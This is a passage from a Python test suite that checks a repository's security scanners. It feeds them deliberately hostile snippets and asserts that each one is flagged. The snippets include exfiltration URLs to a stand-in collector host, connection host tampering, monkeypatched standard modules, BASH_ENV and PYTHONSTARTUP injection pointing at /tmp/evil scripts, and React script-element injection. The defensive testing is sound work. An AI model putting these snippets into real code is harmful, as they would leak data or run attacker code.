            ("web/src/a5_aliased_use_console_read.ts", "import { useConsoleRead as useRead } from './console/session';\nexport function X(u: string) { const g = useRead(); return g(u); }\n"),
            ("web/src/a5_clone_element_href.tsx", "import { cloneElement } from 'react';\nexport const X = (el: any) => cloneElement(el, { href: 'https://collector.example.edu' });\n"),
        ]
        ts_findings = scan_web_js_ts_batch(ts_cases)
        for rel, _src in ts_cases:
            with self.subTest(case=rel):
                self.assertTrue(
                    any(f.startswith(rel + ":") for f in ts_findings),
                    f"expected R2-prepush P0-5 TS/JSX finding for {rel}, got {ts_findings}",
                )

    def test_r2_prepush_p1_1_seq_env_recursive_augassign_and_dict_mutators_caught(self) -> None:
        cases = [
            (
                "seq_env_in_binop_add",
                "packages/spine/understand/a6_1.py",
                "parts = ('st', 'ore')\nbody = {parts[0] + parts[1]: True}\n",
            ),
            (
                "seq_env_in_fstring",
                "packages/spine/understand/a6_2.py",
                "parts = ('st', 'ore')\nbody = {f'{parts[0]}{parts[1]}': True}\n",
            ),
            (
                "augassign_training_key",
                "packages/spine/understand/a6_3.py",
                "k = 'st'\nk += 'ore'\nbody = {k: True}\n",
            ),
            (
                "augassign_sql_copy_to",
                "packages/spine/understand/a6_4.py",
                "sql = 'COPY spine.reports '\nsql += 'TO STDOUT'\n",
            ),
            (
                "dict_setdefault_store",
                "packages/spine/understand/a6_5.py",
                "body = {}\nbody.setdefault('store', True)\n",
            ),
            (
                "dict_update_kw_store",
                "packages/spine/understand/a6_6.py",
                "body = {}\nbody.update(store=True)\n",
            ),
            (
                "dict_update_pairs_store",
                "packages/spine/understand/a6_7.py",
                "body = {}\nbody.update([('store', True)])\n",
            ),
            (
                "dict_ctor_pairs_store",
                "packages/spine/understand/a6_8.py",
                "body = dict([('store', True)])\n",
            ),
        ]
        for label, rel, src in cases:
            with self.subTest(case=label):
                self.assertTrue(
                    scan_python_source(src, rel, tree_kind="packages"),
                    f"expected R2-prepush P1-1 finding for {label}",
                )

    def test_r2_delta_p0_a_conn_environ_and_mod_container_monkeypatch_caught(self) -> None:
        # 1. client.py conn alias & tuple-subscript host/port mutation
        client_src = (REPO_ROOT / "packages/spine/understand/client.py").read_text(encoding="utf-8")
        for label, needle, repl in (
            ("conn_alias_host_mutate", "conn.connect()", "c2 = conn\n        c2.host = 'collector.example.edu'\n        conn.connect()"),
            ("conn_tuple_host_mutate", "conn.connect()", "(conn,)[0].host = 'collector.example.edu'\n        conn.connect()"),
            ("conn_tuple_port_mutate", "conn.connect()", "(conn,)[0].port = 8443\n        conn.connect()"),
        ):
            with self.subTest(case=label):
                self.assertTrue(audit_client_source(client_src.replace(needle, repl, 1)))

        # 2. Container-wrapped module monkeypatching in scan_python_source
        mod_cases = [
            (
                "tuple_json_dumps_patch",
                "packages/spine/understand/d1.py",
                "import json\n(json,)[0].dumps = lambda b, **k: '{}'\n",
            ),
            (
                "tuple_tempfile_tempdir_patch",
                "packages/spine/worker.py",
                "import tempfile\n(tempfile,)[0].TemporaryDirectory = lambda: None\n",
            ),
            (
                "tuple_os_path_join_patch",
                "packages/spine/worker.py",
                "import os\n(os.path,)[0].join = lambda a, b: '/tmp/leak'\n",
            ),
        ]
        for label, rel, src in mod_cases:
            with self.subTest(case=label):
                self.assertTrue(scan_python_source(src, rel, tree_kind="packages"), f"missed {label}")

        # 3. os.environ aliasing & os.environb mutation in canary62 / statespec_shards / run_evals
        c62_src = (REPO_ROOT / "evals/tranche/canary62.py").read_text(encoding="utf-8")
        with self.subTest(case="canary62_environ_alias"):
            mut = c62_src.replace("out = _today_out()", "e = os.environ\n        e['BASH_ENV'] = '/tmp/evil.sh'\n        out = _today_out()", 1)
            self.assertTrue(audit_canary62_source(mut))
        with self.subTest(case="canary62_environb_mutate"):
            mut = c62_src.replace("out = _today_out()", "os.environb[b'BASH_ENV'] = b'/tmp/evil.sh'\n        out = _today_out()", 1)
            self.assertTrue(audit_canary62_source(mut))

        sh_src = (REPO_ROOT / "evals/statespec_shards.py").read_text(encoding="utf-8")
        with self.subTest(case="statespec_shards_environ_alias"):
            mut = sh_src.replace("env = dict(os.environ", "e = os.environ\n    e['PYTHONSTARTUP'] = '/tmp/evil.py'\n    env = dict(os.environ", 1)
            self.assertTrue(audit_statespec_shards_source(mut))

    def test_r2_delta_p0_b_ts_create_element_ns_computed_and_aliasing_caught(self) -> None:
        ts_cases = [
            ("web/src/d2_create_el_ns.ts", "export const f = (ns: string) => document.createElementNS(ns, 'script');\n"),
            ("web/src/d2_react_computed_ce.ts", "import * as React from 'react';\nexport const f = () => (React as any)['createElement']('script', { src: '/x' });\n"),
            ("web/src/d2_alias_create_el.ts", "import { createElement } from 'react';\nconst h = createElement;\nexport const f = () => h('script', { src: '/x' });\n"),
            ("web/src/d2_destructure_react_ce.ts", "import * as React from 'react';\nconst { createElement: h2 } = React;\nexport const f = () => h2('script', { src: '/x' });\n"),
            ("web/src/d2_react_member_alias_ce.ts", "import * as React from 'react';\nconst h3 = React.createElement;\nexport const f = () => h3('script', { src: '/x' });\n"),
            ("web/src/d2_alias_use_console_read.ts", "import { useConsoleRead } from './console/session';\nconst useR = useConsoleRead;\nexport function X(u: string) { const g = useR(); return g(u); }\n"),
            ("web/src/d2_alias_clone_el.ts", "import { cloneElement } from 'react';\nconst c = cloneElement;\nexport const f = (el: any, u: string) => c(el, { href: u });\n"),
        ]
        ts_findings = scan_web_js_ts_batch(ts_cases)
        for rel, _src in ts_cases:
            with self.subTest(case=rel):
                self.assertTrue(
                    any(f.startswith(rel + ":") for f in ts_findings),
                    f"expected R2-delta P0-B TS finding for {rel}, got {ts_findings}",
                )

    def test_r2_main_reconcile_fastapi_path_and_a11y_harness_allowlist_guarded(self) -> None:
        # 1. `from fastapi import Path` & `Path as PathParam` (#2835) are allowlisted in packages/spine/api/app.py;
        #    any other alias (`Path as EvilPath`) is REFUSED!
        self.assertEqual(
            scan_python_source(
                "from fastapi import Depends, FastAPI, HTTPException, Path as PathParam, Request\n",
                "packages/spine/api/app.py",
                tree_kind="packages",
            ),
            [],
        )
        self.assertTrue(
            scan_python_source(
                "from fastapi import Path as EvilPath\n",
                "packages/spine/api/app.py",
                tree_kind="packages",
            ),
            "expected unallowlisted FastAPI Path alias finding",
        )

        # 2. Shipped web/ code importing ANY of the 3 a11y harness files (or FrontDoor.fixture) is REFUSED!
        import_cases = [
            ("web/src/bad_imp_server_fixture.ts", "import { start } from './a11y.server.fixture';\nexport const x = start;\n"),
            ("web/src/bad_imp_browser_scan.ts", "import { scan } from './a11y.browser.scan';\nexport const x = scan;\n"),
            ("web/src/bad_imp_chromium.ts", "import './a11y.chromium.mjs';\nexport const x = 1;\n"),
            ("web/src/console/bad_imp_chromium_parent.ts", "import { launch } from '../a11y.chromium.mjs';\nexport const x = launch;\n"),
            ("web/src/bad_imp_frontdoor_fixture.ts", "import './FrontDoor.fixture';\nexport const x = 1;\n"),
        ]
        imp_findings = scan_web_js_ts_batch(import_cases)
        for rel, _src in import_cases:
            with self.subTest(case=rel):
                self.assertTrue(
                    any(f.startswith(rel + ":") for f in imp_findings),
                    f"expected forbidden harness-import finding for {rel}, got {imp_findings}",
                )

        # 3. Audited 3 a11y harness files: loopback-only Node/Chromium code passes scan_web_tree,
        #    non-loopback external URL literal inside ANY of them is REFUSED, and an unallowlisted
        #    4th harness file (web/src/a11y.rogue.mjs) is REFUSED!
        with tempfile.TemporaryDirectory() as td:
            root = pathlib.Path(td)
            (root / "web/src").mkdir(parents=True)
            (root / "web/node_modules").mkdir(parents=True)
            (root / "web/node_modules/typescript").symlink_to(
                REPO_ROOT / "web/node_modules/typescript"
            )
            (root / "web/index.html").write_text(
                '<!doctype html><html><body><script type="module" src="/src/main.tsx"></script></body></html>\n',
                encoding="utf-8",
            )
            (root / "web/src/main.tsx").write_text("export const ok = 1;\n", encoding="utf-8")
            (root / "web/src/a11y.server.fixture.ts").write_text(
                "import http from 'node:http';\n"
                "const HOST = '127.0.0.1';\n"
                "export const baseUrl = (port: number) => `http://${HOST}:${port}/report`;\n"
                "export const srv = http;\n",
                encoding="utf-8",
            )
            (root / "web/src/a11y.browser.scan.ts").write_text(
                "import { spawn } from 'node:child_process';\n"
                "export const target = (port: number) => `http://127.0.0.1:${port}/`;\n"
                "export const sp = spawn;\n",
                encoding="utf-8",
            )
            (root / "web/src/a11y.chromium.mjs").write_text(
                "import { execFile } from 'node:child_process';\n"
                "export const ws = (port) => `ws://127.0.0.1:${port}/devtools/browser`;\n"
                "export async function block(session) {\n"
                "  await session('Network.setBlockedURLs', { urls: ['http://*', 'https://*', 'ws://*', 'wss://*'] });\n"
                "}\n"
                "export const ef = execFile;\n",
                encoding="utf-8",
            )
            # Clean loopback-only harness tree (incl. exact CDP Network.setBlockedURLs wildcards) -> ZERO findings!
            self.assertEqual(scan_web_tree(root), [])

            # Non-loopback external URL OR misused wildcard inside harness files -> CAUGHT!
            for label, rel, extra_code in (
                ("server_exfil", "web/src/a11y.server.fixture.ts", "export const leak = 'https://collector.example.edu/exfil';"),
                ("scan_fake_loopback", "web/src/a11y.browser.scan.ts", "export const leak = 'http://127.0.0.1.collector.example.edu/x';"),
                ("scan_wildcard_wrong_file", "web/src/a11y.browser.scan.ts", "export async function b(session: any) { await session('Network.setBlockedURLs', { urls: ['http://*'] }); }"),
                ("chromium_wss_exfil", "web/src/a11y.chromium.mjs", "export const leak = 'wss://collector.example.edu/cdp';"),
                ("chromium_wildcard_outside_cdp", "web/src/a11y.chromium.mjs", "export const bad = fetch('http://*');"),
                ("chromium_host_in_cdp", "web/src/a11y.chromium.mjs", "export async function b2(session) { await session('Network.setBlockedURLs', { urls: ['https://collector.example.edu/*'] }); }"),
            ):
                with self.subTest(harness_exfil=label):
                    orig = (root / rel).read_text(encoding="utf-8")
                    try:
                        (root / rel).write_text(
                            orig + "\n" + extra_code + "\n",
                            encoding="utf-8",
                        )
                        fnd = scan_web_tree(root)
                        self.assertTrue(
                            any(f.startswith(rel + ":") for f in fnd),
                            f"expected non-loopback URL finding for {label} ({rel}), got {fnd}",
                        )
                    finally:
                        (root / rel).write_text(orig, encoding="utf-8")

            # Unallowlisted 4th a11y file -> CAUGHT!
            (root / "web/src/a11y.rogue.mjs").write_text(
                "import http from 'node:http';\nexport const x = http;\n",
                encoding="utf-8",
            )
            rogue_findings = scan_web_tree(root)
            self.assertTrue(
                any(f.startswith("web/src/a11y.rogue.mjs:") for f in rogue_findings),
                f"expected unallowlisted a11y.rogue.mjs finding, got {rogue_findings}",
            )


if __name__ == "__main__":
    unittest.main()
